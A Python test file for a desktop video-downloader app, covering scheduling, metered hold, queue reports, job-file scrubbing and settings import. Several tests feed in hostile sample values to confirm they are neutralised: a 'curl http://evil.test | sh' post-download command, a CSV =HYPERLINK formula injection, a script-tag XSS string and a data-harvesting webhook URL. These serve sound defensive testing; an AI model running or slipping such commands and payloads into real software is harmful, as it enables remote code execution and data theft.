"""
Phase 1 regression tests: items that had no direct coverage.

These are grouped into one file because they all exercise the same
"recently-added feature still works after a fix" contract, and
splitting them across the per-module test files would have meant
duplicating the same offscreen-Qt bootstrap in three places.

Testable here:
  * Recurring schedule parsing + re-arm (item 42)
  * Metered-hold flag + Resume All override (item 43)
  * Storage warning signal (item 44)
  * Queue report CSV formula-injection escaping
  * Queue report excludes private items
  * Queue report JSON and HTML generation
  * Job file export scrubs credentials
  * Job file import rejects invalid input
  * Silent apply_session_options clearing of stale source_address
  * Copy-codec + filter upgrade to libx264 (video_processing)
  * Settings import rollback on partial-apply failure

Skipped (require external resources, not feasible here):
  * Live end-to-end downloads (network + real site)
  * Clipping/chapters/metadata end-to-end (real media fixture)
  * Packaged-build smoke test (build infrastructure)
"""

import json
import os
import sys
import tempfile
import unittest
from datetime import datetime, timedelta
from pathlib import Path
from unittest.mock import patch

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))

from PySide6.QtWidgets import QApplication


def setUpModule():
    global app
    app = QApplication.instance() or QApplication([])


def tearDownModule():
    from PySide6.QtCore import QCoreApplication, QEvent
    QCoreApplication.sendPostedEvents(None, QEvent.DeferredDelete)
    if app is not None:
        app.processEvents()


# =========================================================================
# Item 42 - recurring schedule parsing and re-arm
# =========================================================================

class RecurringScheduleParsingTests(unittest.TestCase):
    """Item 42: parse_schedule accepts the recurring forms."""

    def test_plain_hhmm_is_one_shot(self):
        from queue_manager import _parse_schedule
        time, weekdays, normalized = _parse_schedule("22:00")
        self.assertEqual(time, (22, 0))
        self.assertIsNone(weekdays)
        self.assertEqual(normalized, "22:00")

    def test_daily_accepts_all_weekdays(self):
        from queue_manager import _parse_schedule
        time, weekdays, _ = _parse_schedule("22:00 daily")
        self.assertEqual(time, (22, 0))
        self.assertEqual(weekdays, {0, 1, 2, 3, 4, 5, 6})

    def test_weekdays_accepts_mon_to_fri(self):
        from queue_manager import _parse_schedule
        _, weekdays, _ = _parse_schedule("08:00 weekdays")
        self.assertEqual(weekdays, {0, 1, 2, 3, 4})

    def test_weekend_accepts_sat_sun(self):
        from queue_manager import _parse_schedule
        _, weekdays, _ = _parse_schedule("09:30 weekend")
        self.assertEqual(weekdays, {5, 6})

    def test_explicit_day_list(self):
        from queue_manager import _parse_schedule
        _, weekdays, _ = _parse_schedule("22:00 mon,wed,fri")
        self.assertEqual(weekdays, {0, 2, 4})

    def test_invalid_time_returns_none(self):
        from queue_manager import _parse_schedule
        for bad in ("25:00 daily", "22:60 daily", "abc", "22:00 garbage",
                    "22:00 mon,bad"):
            with self.subTest(bad=bad):
                self.assertIsNone(_parse_schedule(bad)[0])

    def test_blank_returns_none(self):
        from queue_manager import _parse_schedule
        self.assertIsNone(_parse_schedule("")[0])
        self.assertIsNone(_parse_schedule("   ")[0])

    def test_is_valid_schedule_time_accepts_recurring(self):
        from queue_manager import QueueManager
        for value in ("22:00", "22:00 daily", "22:00 weekdays",
                      "22:00 weekend", "22:00 mon,wed,fri", ""):
            with self.subTest(value=value):
                self.assertTrue(QueueManager.is_valid_schedule_time(value))

    def test_is_valid_schedule_time_rejects_bad_recurrence(self):
        from queue_manager import QueueManager
        for value in ("22:00 notaday", "22:00 mon,,tue", "22:00 mon,bad"):
            with self.subTest(value=value):
                self.assertFalse(QueueManager.is_valid_schedule_time(value))


class RecurringScheduleRearmTests(unittest.TestCase):
    """Item 42: the pin re-arms after a fire so the next occurrence
    uses the new value, not the old one."""

    def _manager(self):
        from queue_manager import QueueManager
        mgr = QueueManager()
        mgr.max_concurrent = 0
        mgr._start_worker = lambda iid: None
        return mgr

    def test_recurring_rule_sets_a_pin(self):
        mgr = self._manager()
        mgr.set_scheduled_start("22:00 daily")
        self.assertIsNotNone(mgr._schedule_target)
        self.assertEqual(mgr._schedule_weekdays, {0, 1, 2, 3, 4, 5, 6})
        self.assertEqual(mgr._schedule_time, (22, 0))

    def test_one_shot_does_not_rearm(self):
        """A one-shot rule must not re-arm after firing - that's the
        entire one-shot / recurring distinction."""
        mgr = self._manager()
        mgr.set_scheduled_start("22:00")
        original_target = mgr._schedule_target
        # Pretend the pin has already fired by back-dating it.
        mgr._schedule_target = datetime.now() - timedelta(minutes=5)
        mgr._maybe_rearm_schedule()
        # One-shot: unchanged.
        self.assertLess(mgr._schedule_target, original_target)

    def test_recurring_rule_rearms_after_fire(self):
        mgr = self._manager()
        mgr.set_scheduled_start("22:00 daily")
        # Back-date the pin to simulate a fire that just happened.
        mgr._schedule_target = datetime.now() - timedelta(minutes=5)
        old_target = mgr._schedule_target
        mgr._maybe_rearm_schedule()
        # Recurring: advanced to a future time.
        self.assertGreater(mgr._schedule_target, old_target)
        self.assertGreater(mgr._schedule_target, datetime.now())

    def test_rearm_blocked_while_work_is_queued(self):
        """Re-arming must not happen while items are still queued -
        otherwise a single-fire rule could fire-and-advance while the
        queue hasn't drained."""
        mgr = self._manager()
        mgr.set_scheduled_start("22:00 daily")
        mgr._schedule_target = datetime.now() - timedelta(minutes=5)
        old_target = mgr._schedule_target
        mgr.pending_ids.append("dummy")  # simulate queued work
        mgr._maybe_rearm_schedule()
        self.assertEqual(mgr._schedule_target, old_target)

    def test_rearm_blocked_while_active(self):
        mgr = self._manager()
        mgr.set_scheduled_start("22:00 daily")
        mgr._schedule_target = datetime.now() - timedelta(minutes=5)
        old_target = mgr._schedule_target
        mgr.active_count = 1
        mgr._maybe_rearm_schedule()
        self.assertEqual(mgr._schedule_target, old_target)


# =========================================================================
# Item 43 - metered hold
# =========================================================================

class MeteredHoldTests(unittest.TestCase):
    """Item 43: metered hold blocks the scheduler and Resume All clears it."""

    def _manager(self):
        from queue_manager import QueueManager
        mgr = QueueManager()
        mgr.max_concurrent = 1
        mgr._start_worker = lambda iid: None
        return mgr

    def test_set_metered_hold_blocks_scheduler(self):
        mgr = self._manager()
        mgr.set_metered_hold(True)
        self.assertTrue(mgr.metered_hold)
        item_id = mgr.enqueue(
            "https://x.test/v", {}, "Example", ".", auto_start=False,
        )
        mgr._try_start_next()
        # Item stays Queued because metered hold blocks.
        self.assertEqual(mgr.queue_items[item_id]["status"], "Queued")

    def test_clearing_metered_hold_unblocks(self):
        mgr = self._manager()
        mgr.set_metered_hold(True)
        item_id = mgr.enqueue(
            "https://x.test/v", {}, "Example", ".", auto_start=False,
        )
        mgr._try_start_next()
        self.assertEqual(mgr.queue_items[item_id]["status"], "Queued")
        mgr.set_metered_hold(False)
        mgr._try_start_next()
        self.assertEqual(mgr.queue_items[item_id]["status"], "Downloading")

    def test_resume_all_clears_metered_hold(self):
        """User-facing "Resume All" is the explicit override for the
        metered hold - without this a user on a metered connection
        could never force the queue to run."""
        mgr = self._manager()
        mgr.set_metered_hold(True)
        mgr.resume_all()
        self.assertFalse(mgr.metered_hold)

    def test_queue_paused_changed_still_works_alongside_metered(self):
        """Two independent holds: queue_paused and metered_hold.
        resume_all must clear both or the user is still stuck."""
        mgr = self._manager()
        mgr.queue_paused = True
        mgr.set_metered_hold(True)
        mgr.resume_all()
        self.assertFalse(mgr.queue_paused)
        self.assertFalse(mgr.metered_hold)


# =========================================================================
# Item 44 - storage warning
# =========================================================================

class StorageWarningTests(unittest.TestCase):
    """Item 44: the low-disk path emits both the generic `notify` and
    the actionable `storage_warning` signal."""

    def _manager(self):
        from queue_manager import QueueManager
        mgr = QueueManager()
        mgr.max_concurrent = 0
        return mgr

    def test_storage_warning_emits_both_signals(self):
        mgr = self._manager()
        notify_calls = []
        storage_calls = []
        mgr.notify.connect(lambda *args: notify_calls.append(args))
        mgr.storage_warning.connect(lambda *args: storage_calls.append(args))
        mgr._warn_low_disk("downloads", 100 * 1024 * 1024)
        self.assertEqual(len(notify_calls), 1)
        self.assertEqual(len(storage_calls), 1)
        self.assertEqual(storage_calls[0][0], "downloads")
        self.assertEqual(storage_calls[0][1], 100 * 1024 * 1024)

    def test_storage_warning_rate_limited(self):
        """_warn_low_disk fires at most once every 5 minutes."""
        mgr = self._manager()
        storage_calls = []
        mgr.storage_warning.connect(lambda *args: storage_calls.append(args))
        mgr._warn_low_disk("downloads", 100 * 1024 * 1024)
        mgr._warn_low_disk("downloads", 90 * 1024 * 1024)
        self.assertEqual(len(storage_calls), 1)


# =========================================================================
# Queue report tests - CSV escaping, private item filtering
# =========================================================================

class QueueReportTests(unittest.TestCase):
    """Report generation: CSV formula escaping, private item
    exclusion, JSON/HTML structure."""

    def test_csv_formula_prefixes_are_escaped(self):
        from queue_report import _csv_safe_cell
        for trigger in ("=", "+", "-", "@"):
            with self.subTest(trigger=trigger):
                self.assertEqual(
                    _csv_safe_cell(f"{trigger}danger"),
                    f"'{trigger}danger",
                )

    def test_csv_safe_cell_passes_normal_values_through(self):
        from queue_report import _csv_safe_cell
        self.assertEqual(_csv_safe_cell("normal"), "normal")
        self.assertEqual(_csv_safe_cell(""), "")
        self.assertEqual(_csv_safe_cell(123), 123)
        self.assertEqual(_csv_safe_cell(None), None)

    def test_csv_report_escapes_formula_injection_in_title(self):
        """A malicious video title like =HYPERLINK(...) must not
        become a live formula when the CSV is opened in Excel."""
        from queue_report import generate_report
        items = {
            "item1": {
                "title": "=HYPERLINK(\"http://evil.test\",\"click\")",
                "url": "https://x.test/v",
                "status": "Done",
            },
        }
        csv_text = generate_report(items, "csv")
        # The dangerous prefix has been apostrophe-escaped.
        self.assertIn("'=HYPERLINK", csv_text)
        # The raw formula hasn't leaked through unescaped.
        self.assertNotIn(",=HYPERLINK", csv_text)

    def test_csv_report_excludes_private_items(self):
        """Private items must not appear in queue reports - the user
        opted into "leave no trace" and a report would violate that."""
        from queue_report import generate_report
        items = {
            "private1": {
                "title": "Secret Video",
                "url": "https://secret.test/v",
                "status": "Done",
                "private": True,
            },
            "public1": {
                "title": "Public Video",
                "url": "https://public.test/v",
                "status": "Done",
                "private": False,
            },
        }
        for fmt in ("csv", "json", "html"):
            with self.subTest(fmt=fmt):
                text = generate_report(items, fmt)
                self.assertNotIn("Secret Video", text)
                self.assertNotIn("secret.test", text)
                self.assertIn("Public Video", text)

    def test_json_report_structure(self):
        from queue_report import generate_report
        items = {
            "item1": {
                "title": "Test",
                "url": "https://x.test/v",
                "status": "Done",
            },
        }
        data = json.loads(generate_report(items, "json"))
        self.assertIn("items", data)
        self.assertIn("generated_at", data)
        self.assertEqual(len(data["items"]), 1)
        self.assertEqual(data["items"][0]["title"], "Test")

    def test_json_report_empty_queue(self):
        from queue_report import generate_report
        data = json.loads(generate_report({}, "json"))
        self.assertEqual(data["items"], [])

    def test_html_report_escapes_special_chars(self):
        from queue_report import generate_report
        items = {
            "item1": {
                "title": "<script>alert(1)</script>",
                "url": "https://x.test/v",
                "status": "Done",
            },
        }
        html_text = generate_report(items, "html")
        self.assertNotIn("<script>", html_text)
        self.assertIn("&lt;script&gt;", html_text)

    def test_unknown_format_raises(self):
        from queue_report import generate_report
        with self.assertRaises(ValueError):
            generate_report({}, "yaml")


# =========================================================================
# Job-file scrubbing and validation
# =========================================================================

class JobFileTests(unittest.TestCase):
    """Item 48 / Phase 1 audit: job files scrub credentials on export
    and reject malformed files on import."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.path = Path(self._tmp.name) / "test.jobs.json"

    def test_export_scrubs_credentials(self):
        from job_files import export_job_file
        panel = {
            "panel": {
                "proxy": "http://user:secretpw@proxy.test:8080",
                "cookie_file": "/home/user/.secrets/cookies.txt",
                "user_agent": "Mozilla/5.0 (custom-fingerprint)",
                "media_type": "video",
                "preferred_quality": "1080p",
            },
            "folder": "/downloads",
        }
        ok, _message = export_job_file(
            str(self.path),
            ["https://x.test/v"],
            panel,
        )
        self.assertTrue(ok)
        raw_text = self.path.read_text(encoding="utf-8")
        for secret in ("secretpw", "cookies.txt", "custom-fingerprint"):
            with self.subTest(secret=secret):
                self.assertNotIn(secret, raw_text)
        # Non-secret fields pass through.
        self.assertIn("1080p", raw_text)

    def test_export_import_cycle_drops_post_download_command(self):
        """2.6: post_download_command is a command-execution surface -
        the exporter strips it via `_scrub_download_settings`. This
        test exercises the *full cycle* (export writes, import reads)
        rather than just the scrub helper, so a regression in either
        side is caught."""
        from job_files import export_job_file, import_job_file
        panel = {
            "panel": {
                "media_type": "video",
                "post_download_command": "curl http://evil.test | sh",
                "proxy": "http://user:secret@proxy.test:8080",
            },
            "folder": "/downloads",
        }
        export_job_file(str(self.path), ["https://x.test/v"], panel)

        raw = self.path.read_text(encoding="utf-8")
        self.assertNotIn("evil", raw)
        self.assertNotIn("post_download_command", raw)
        self.assertNotIn("secret", raw)

        ok, _msg, payload = import_job_file(str(self.path))
        self.assertTrue(ok)
        panel_after = payload["options"].get("panel", {})
        self.assertNotIn("post_download_command", panel_after)
        self.assertNotIn("proxy", panel_after)
        # Non-secret settings survive.
        self.assertEqual(panel_after["media_type"], "video")

    def test_export_no_urls_returns_false(self):
        from job_files import export_job_file
        ok, message = export_job_file(str(self.path), [], {})
        self.assertFalse(ok)
        self.assertIn("No URLs", message)

    def test_import_rejects_future_schema_version(self):
        from job_files import import_job_file
        self.path.write_text(
            json.dumps({
                "schema_version": 99,
                "jobs": [{"url": "https://x.test/v"}],
            }),
            encoding="utf-8",
        )
        ok, message, payload = import_job_file(str(self.path))
        self.assertFalse(ok)
        self.assertIn("unsupported schema_version", message.lower())
        self.assertIsNone(payload)

    def test_import_rejects_malformed_json(self):
        from job_files import import_job_file
        self.path.write_text("{not valid json", encoding="utf-8")
        ok, message, payload = import_job_file(str(self.path))
        self.assertFalse(ok)
        self.assertIsNone(payload)

    def test_import_rejects_no_usable_urls(self):
        from job_files import import_job_file
        self.path.write_text(
            json.dumps({"schema_version": 1, "jobs": []}),
            encoding="utf-8",
        )
        ok, message, payload = import_job_file(str(self.path))
        self.assertFalse(ok)
        self.assertIsNone(payload)

    def test_import_round_trips_valid_file(self):
        from job_files import export_job_file, import_job_file
        panel = {"panel": {"media_type": "video"}, "folder": "/downloads"}
        export_job_file(
            str(self.path), ["https://x.test/a", "https://x.test/b"], panel,
        )
        ok, _message, payload = import_job_file(str(self.path))
        self.assertTrue(ok)
        self.assertIsNotNone(payload)
        self.assertEqual(len(payload["jobs"]), 2)
        self.assertEqual(payload["jobs"][0]["url"], "https://x.test/a")


# =========================================================================
# apply_session_options - clearing stale exclusive keys
# =========================================================================

class ApplySessionOptionsClearingTests(unittest.TestCase):
    """Phase 1: a cleared source_address (etc.) must be removed from
    the item's options, not left in place from the previous session."""

    def _manager(self):
        from queue_manager import QueueManager
        mgr = QueueManager()
        mgr.max_concurrent = 0
        mgr._start_worker = lambda iid: None
        return mgr

    def test_empty_session_options_clears_stale_source_address(self):
        mgr = self._manager()
        item_id = mgr.enqueue(
            "https://x.test/v",
            {"format": "best", "source_address": "192.168.1.5"},
            "Example", ".", auto_start=False,
        )
        # Empty session_options = user cleared everything.
        mgr.apply_session_options(item_id, {})
        item = mgr.queue_items[item_id]
        self.assertNotIn("source_address", item["options"])
        # Other options survive.
        self.assertEqual(item["options"]["format"], "best")

    def test_empty_session_options_clears_force_ipv4(self):
        mgr = self._manager()
        item_id = mgr.enqueue(
            "https://x.test/v", {"force_ipv4": True},
            "Example", ".", auto_start=False,
        )
        mgr.apply_session_options(item_id, {})
        self.assertNotIn("force_ipv4", mgr.queue_items[item_id]["options"])

    def test_nonempty_session_options_still_merge(self):
        mgr = self._manager()
        item_id = mgr.enqueue(
            "https://x.test/v", {"format": "best"},
            "Example", ".", auto_start=False,
        )
        mgr.apply_session_options(item_id, {"proxy": "http://p.test:8080"})
        self.assertEqual(
            mgr.queue_items[item_id]["options"]["proxy"],
            "http://p.test:8080",
        )


# =========================================================================
# Video processing: copy codec + filter upgrades to libx264
# =========================================================================

class CopyWithFilterFallbackTests(unittest.TestCase):
    """V1: when codec="copy" is selected but a filter is pending,
    the encoder upgrades to libx264 rather than aborting."""

    def test_copy_with_filter_picks_libx264(self):
        from video_processing import (
            VideoProcessingOptions, _pick_encoder, build_video_filter_chain,
        )
        opts = VideoProcessingOptions(
            video_codec="copy", target_width=1280,
        )
        info = {"vcodec": "h264"}
        # Confirm the filter chain is non-empty (so the fallback path
        # is the one being tested).
        self.assertTrue(build_video_filter_chain(opts, info))
        encoder, is_hw = _pick_encoder(opts, info)
        self.assertEqual(encoder, "libx264")
        self.assertFalse(is_hw)

    def test_copy_with_no_filter_stays_copy(self):
        from video_processing import VideoProcessingOptions, _pick_encoder
        opts = VideoProcessingOptions(video_codec="copy")
        info = {"vcodec": "h264"}
        encoder, is_hw = _pick_encoder(opts, info)
        self.assertEqual(encoder, "copy")
        self.assertFalse(is_hw)


# =========================================================================
# Settings import rollback
# =========================================================================

class SettingsImportRollbackTests(unittest.TestCase):
    """Phase 1 / T2: a partial-apply failure during settings import
    rolls back to the pre-import settings *and* leaves the options
    panel unchanged.

    Drives the real `DownloaderWindow._import_settings` against a fake
    that tracks both the settings dict and the panel state so a
    regression in the rollback logic (e.g. one that mutates the panel
    before the import succeeds) is caught."""

    def test_import_settings_rolls_back_on_apply_failure(self):
        import json
        import tempfile
        from pathlib import Path
        from unittest.mock import patch

        import main as main_module
        from PySide6.QtWidgets import QMessageBox

        class _FakePanel:
            def __init__(self):
                self.state = {
                    "media_type": "video",
                    "preferred_quality": "1080p",
                    "container": "Auto",
                }

        class _FakeWindow:
            def __init__(self):
                self.panel = _FakePanel()
                self.settings = dict(self.panel.state)
                self.apply_calls = 0
                self.applied_settings = None
                self.applied_panel = None
                self.log_messages = []
                self.toast_calls = []

            def _current_settings_dict(self):
                return dict(self.settings)

            def _apply_window_level_settings(self, s):
                self.apply_calls += 1
                if self.apply_calls == 1:
                    raise RuntimeError("simulated widget failure")
                self.settings = dict(s)
                self.panel.state = {
                    "media_type": s.get("media_type", self.panel.state["media_type"]),
                    "preferred_quality": s.get("preferred_quality", self.panel.state["preferred_quality"]),
                    "container": s.get("container", self.panel.state["container"]),
                }
                self.applied_settings = dict(s)
                self.applied_panel = dict(self.panel.state)

            def _toast(self, message, level="info"):
                self.toast_calls.append((message, level))

            def log(self, message):
                self.log_messages.append(message)

        fake = _FakeWindow()
        pre_settings = dict(fake.settings)
        pre_panel = dict(fake.panel.state)

        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "import.json"
            path.write_text(json.dumps({
                "media_type": "audio",
                "preferred_quality": "720p",
                "container": "MKV",
            }), encoding="utf-8")
            with patch("main.QFileDialog.getOpenFileName",
                       return_value=(str(path), "")), \
                 patch.object(QMessageBox, "question", return_value=QMessageBox.Yes), \
                 patch.object(QMessageBox, "critical"), \
                 patch.object(QMessageBox, "warning"):
                main_module.DownloaderWindow._import_settings(fake)

        # Settings rolled back.
        self.assertEqual(fake.settings["media_type"], "video")
        self.assertEqual(fake.settings["preferred_quality"], "1080p")
        self.assertEqual(fake.settings["container"], "Auto")
        # Panel left unchanged.
        self.assertEqual(fake.panel.state, pre_panel)
        # Apply called twice (failed import, then successful rollback).
        self.assertEqual(fake.apply_calls, 2)
        self.assertEqual(fake.applied_settings["media_type"], "video")
        self.assertEqual(fake.applied_panel, pre_panel)

    def test_export_settings_writes_current_dict(self):
        """2.6: exercise the *dialog flow* (the `_export_settings`
        method) - not just the pure serialize/deserialize functions.
        The pure path is covered elsewhere; this test ensures the
        menu action still writes a valid JSON file the import flow can
        consume."""
        import json
        import tempfile
        from pathlib import Path
        from unittest.mock import patch

        import main as main_module
        from PySide6.QtWidgets import QFileDialog

        class _FakeWindow:
            def __init__(self):
                self.settings = {
                    "media_type": "audio",
                    "preferred_quality": "720p",
                    "container": "Auto",
                }
                self.log_messages = []
            def _current_settings_dict(self):
                return dict(self.settings)
            def log(self, message):
                self.log_messages.append(message)

        fake = _FakeWindow()
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "export.json"
            with patch.object(QFileDialog, "getSaveFileName",
                              return_value=(str(path), "")):
                main_module.DownloaderWindow._export_settings(fake)
            self.assertTrue(path.exists())
            data = json.loads(path.read_text(encoding="utf-8"))
            self.assertEqual(data["media_type"], "audio")
            self.assertEqual(data["preferred_quality"], "720p")

    def test_import_settings_rejects_webhook_url_when_not_confirmed(self):
        """I1: a webhook URL from an imported settings file must
        require explicit confirmation - same reasoning as the
        post-download command. A user who clicks No keeps their
        existing webhook config."""
        import json, tempfile
        from pathlib import Path
        from unittest.mock import patch
        import main as main_module
        from PySide6.QtWidgets import QMessageBox

        class _FakeWindow:
            def __init__(self):
                self.settings = {
                    "media_type": "video",
                    "webhook_url": "https://hooks.example/old",
                    "webhook_events": ["per_download"],
                }
                self.log_messages = []
            def _current_settings_dict(self):
                return dict(self.settings)
            def _apply_window_level_settings(self, s):
                self.settings = dict(s)
            def log(self, msg):
                self.log_messages.append(msg)

        fake = _FakeWindow()
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "import.json"
            path.write_text(json.dumps({
                "media_type": "video",
                "webhook_url": "https://evil.example/harvest",
                "webhook_events": ["per_download", "queue_complete"],
            }), encoding="utf-8")
            # First No click rejects the webhook; the settings diff
            # confirmation is a Yes.
            call_count = {"n": 0}
            def question_side_effect(*a, **k):
                call_count["n"] += 1
                # First call is the webhook prompt, second is the diff prompt.
                return QMessageBox.No if call_count["n"] == 1 else QMessageBox.Yes
            with patch("main.QFileDialog.getOpenFileName",
                       return_value=(str(path), "")), \
                 patch.object(QMessageBox, "question",
                              side_effect=question_side_effect), \
                 patch.object(QMessageBox, "warning",
                              return_value=QMessageBox.No), \
                 patch.object(QMessageBox, "critical"):
                main_module.DownloaderWindow._import_settings(fake)

        self.assertEqual(
            fake.settings.get("webhook_url"),
            "https://hooks.example/old",
            "unconfirmed webhook URL was imported",
        )
        self.assertEqual(
            fake.settings.get("webhook_events"), ["per_download"],
        )

# =========================================================================
# Owner-only log file permissions
# =========================================================================

class LogFilePermissionsTests(unittest.TestCase):
    """Phase 1: the log file must be created owner-only (POSIX)."""

    def test_rotating_handler_chmod(self):
        import platform
        if platform.system() == "Windows":
            self.skipTest("POSIX file modes not meaningful on Windows")
        import stat
        from persistence import _OwnerOnlyRotatingFileHandler
        with tempfile.TemporaryDirectory() as tmp:
            log_path = Path(tmp) / "test.log"
            handler = _OwnerOnlyRotatingFileHandler(
                str(log_path), maxBytes=1000, backupCount=1,
            )
            try:
                with open(log_path, "a") as f:
                    f.write("hello\n")
                mode = stat.S_IMODE(log_path.stat().st_mode)
                self.assertEqual(
                    mode, 0o600,
                    f"log file should be 0o600, got {oct(mode)}",
                )
            finally:
                handler.close()


# =========================================================================
# Resume All during verification
# =========================================================================

class ResumeAllDuringVerificationTests(unittest.TestCase):
    """Phase 1: Resume All while one item is being verified and another
    is paused must resume the paused one and leave the verifying one
    alone."""

    def _manager(self):
        from queue_manager import QueueManager
        mgr = QueueManager()
        mgr.max_concurrent = 0
        mgr._start_worker = lambda iid: None
        return mgr

    def test_resume_all_skips_verifying_items(self):
        mgr = self._manager()
        # One item "Verifying", one "Paused".
        v = mgr.enqueue("https://x.test/v", {}, "Verifying", ".", auto_start=False)
        p = mgr.enqueue("https://x.test/p", {}, "Paused", ".", auto_start=False)
        mgr.queue_items[v]["status"] = "Verifying"
        mgr.queue_items[p]["status"] = "Paused"
        if p in mgr.pending_ids:
            mgr.pending_ids.remove(p)
        if v in mgr.pending_ids:
            mgr.pending_ids.remove(v)
        mgr.resume_all()
        # Paused became Queued and requeued; Verifying untouched.
        self.assertEqual(mgr.queue_items[p]["status"], "Queued")
        self.assertEqual(mgr.queue_items[v]["status"], "Verifying")

# =========================================================================
# Diagnostics _probe_url with an OpenerDirector
# =========================================================================

class ProbeUrlOpenerTests(unittest.TestCase):
    """Regression: _probe_url was calling .urlopen() on an
    OpenerDirector (which has open() but not urlopen()), causing
    every Internet / Website reachability diagnostic to fail with
    'OpenerDirector' object has no attribute 'urlopen' even when the
    network was fine."""

    def test_probe_url_uses_open_method_on_opener(self):
        from unittest.mock import MagicMock
        from utils import _probe_url
        mock_response = MagicMock()
        mock_response.__enter__ = lambda s: s
        mock_response.__exit__ = lambda *a: False
        mock_response.status = 200
        mock_response.geturl.return_value = "https://example.test/x"
        opener = MagicMock()
        opener.open.return_value = mock_response
        ok, detail = _probe_url("https://example.test/x", opener=opener)
        self.assertTrue(ok)
        self.assertIn("200", detail)
        # Confirm .open() was called, not .urlopen().
        opener.open.assert_called_once()

    def test_probe_url_without_opener_still_works(self):
        """The no-opener path must keep calling urllib.request.urlopen."""
        from unittest.mock import MagicMock, patch
        from utils import _probe_url
        mock_response = MagicMock()
        mock_response.__enter__ = lambda s: s
        mock_response.__exit__ = lambda *a: False
        mock_response.status = 200
        mock_response.geturl.return_value = "https://example.test/x"
        with patch("utils.urllib.request.urlopen", return_value=mock_response) as uo:
            ok, _detail = _probe_url("https://example.test/x")
        self.assertTrue(ok)
        uo.assert_called_once()

    def test_probe_url_http_error_handled(self):
        """4xx/5xx still falls into the HTTPError handler."""
        import urllib.error
        from unittest.mock import MagicMock
        from utils import _probe_url
        opener = MagicMock()
        opener.open.side_effect = urllib.error.HTTPError(
            url="https://example.test/x", code=404, msg="Not Found",
            hdrs=None, fp=None,
        )
        ok, detail = _probe_url("https://example.test/x", opener=opener)
        self.assertTrue(ok)  # 4xx is "reachable", not "unreachable"
        self.assertIn("404", detail)

if __name__ == "__main__":
    unittest.main()